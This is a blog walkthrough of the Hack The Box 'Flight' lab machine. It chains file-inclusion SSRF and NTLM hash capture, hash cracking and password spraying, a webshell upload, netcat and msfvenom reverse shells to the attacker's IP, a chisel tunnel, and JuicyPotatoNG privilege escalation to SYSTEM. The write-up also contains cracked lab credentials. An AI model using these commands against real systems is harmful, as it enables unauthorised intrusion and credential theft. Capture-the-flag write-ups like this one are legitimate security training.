---
title: "Hackthebox Flight Walkthrough"
description: "Hackthebox Flight Walkthrough"
date: 2026-11-24 12:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Flight,Walkthrough,Windows]
image :
    path : /assets/img/flight/banner.png
---

- Flight is a Windows Hard Level Machine . we start with a web server that is vulnerable to a file inclusion that we turn into an SSRF to steal a service account hash , crack our way to a second user , abuse a writable web share to land a reverse shell , pivot to an internal development site , and finally abuse SeImpersonate with JuicyPotatoNG to get SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- starting with the usual nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Flight]
└─$ nmap -sC -sV -p- 10.129.228.120 --min-rate=5000 -oN flight.htb        
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.52 ((Win64) OpenSSL/1.1.1m PHP/8.1.1)
|_http-title: g0 Aviation
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: flight.htb)
445/tcp   open  microsoft-ds?
5985/tcp  open  http ... 
Service Info: Host: G0; OS: Windows
```

- so a domain controller running flight.htb with an apache web server on top . the site is a simple aviation page , so i fuzzed for virtual hosts and found a school subdomain .

```
ffuf -u "http://flight.htb" -H "Host: FUZZ.flight.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt  -fs 7069
```

![](/assets/img/flight/20251215222852.png)

- i added both flight.htb and school.flight.htb into my hosts file and browsed over to the school vhost .

```
10.129.228.120	flight.htb school.flight.htb
```

![](/assets/img/flight/20251215223250.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the school page loads its content through a view parameter like index.php?view=blog.html . that screams file inclusion , and since this is a windows box i can abuse it as an SSRF by pointing it at a UNC path on my machine . i fired up responder and requested a path back to myself .

```
http://school.flight.htb/index.php?view=//10.10.14.69/something
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Flight]
└─$ sudo responder -I tun0
[SMB] NTLMv2-SSP Client   : 10.129.228.120
[SMB] NTLMv2-SSP Username : flight\svc_apache
[SMB] NTLMv2-SSP Hash     : svc_apache::flight:a1067c0aae3e3592:...
```

- the box reached out and leaked the svc_apache NetNTLMv2 hash . straight into hashcat with mode 5600 .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Flight]
└─$ hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
SVC_APACHE::flight:a1067c0aae3e3592:...:S@Ss!K@*t13
Status...........: Cracked
```

```
svc_apache:S@Ss!K@*t13
```

- with svc_apache creds i mapped the SMB shares and ran a rid brute to pull the full list of domain users .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/Flight/CVE-2024-4577]
└─$ smbmap -H 10.129.228.120 -u svc_apache -p 'S@Ss!K@*t13'
	Shared                                            	READ ONLY	
	Users                                             	READ ONLY	
	Web                                               	READ ONLY	
```

```
Administrator
Guest
krbtgt
S.Moon
R.Cold
L.Kein
M.Gold
C.Bum
W.Walker
I.Francis
D.Truff
V.Stevens
svc_apache
O.Possum
```

- since we already have a valid password i turned around and did a password spray / responder trick against the other users , and i managed to capture and crack the hash for c.bum .

![](/assets/img/flight/20251215233812.png)

![](/assets/img/flight/20251215233947.png)

```
c.bum:Tikkycoll_431012284
```

- c.bum is a member of the WebDevs group , and when i checked the SMB shares again as c.bum i had WRITE access to the Web share . that share hosts the content for both flight.htb and school.flight.htb , so i can drop a webshell there and have it executed by the web server .

![](/assets/img/flight/20251216001012.png)

- i uploaded a small php command shell into the school.flight.htb directory on the Web share .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Flight]
└─$ smbclient \\\\10.129.228.120\\Web -U c.bum
smb: \> cd school.flight.htb\
smb: \school.flight.htb\> put php-reverse-shell.php
smb: \school.flight.htb\> put nc.exe
```

- the files were getting cleaned up automatically on a timer , so i worked quickly . i grabbed nc64.exe and triggered a reverse shell through the webshell .

```
nc64.exe -e cmd.exe 10.10.14.69 1234
```

![](/assets/img/flight/20251216003031.png)

![](/assets/img/flight/20251216003003.png)

- and we have a reverse shell on the box . the user flag is sitting in c.bum's directory .

```
C:\> type C:\Users\C.Bum\Desktop\user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating the box i noticed that there is a second site inside C:\inetpub\development which is not exposed externally . this development app is served by IIS and runs under a service account , so if i can get code execution there i will land as the apppool identity which has SeImpersonate .

```
C:\inetpub>dir
12/15/2025  06:37 PM    <DIR>          development
```

- i generated an aspx reverse shell with msfvenom and dropped it into the development folder .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Flight]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.69 LPORT=4545 -a x64 -f aspx > shell.aspx
```

- since the development site only listens internally i set up a chisel tunnel to reach it , then browsed to my shell.aspx through the tunnel to fire the payload .

```
./chisel_1.8.1_linux_arm64 server -p 1111 --reverse
```

```
.\chisel_1.8.1_windows_amd64 client 10.10.14.60:1111 R:8000:127.0.0.1:8000
```

![](/assets/img/flight/20251216155023.png)

- that landed me a shell as the IIS apppool account , which holds SeImpersonate . this is the classic potato scenario , so i uploaded JuicyPotatoNG and used it to run a command as SYSTEM .

```
C:\temp>.\jp.exe -t * -p "C:\Windows\system32\cmd.exe" -a "/c C:\Temp\nc64.exe 10.10.14.69 4342 -e cmd"
```

![](/assets/img/flight/20251216160601.png)

![](/assets/img/flight/20251216160400.png)

- with SYSTEM in hand i read the root flag .

```
C:\Temp>type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
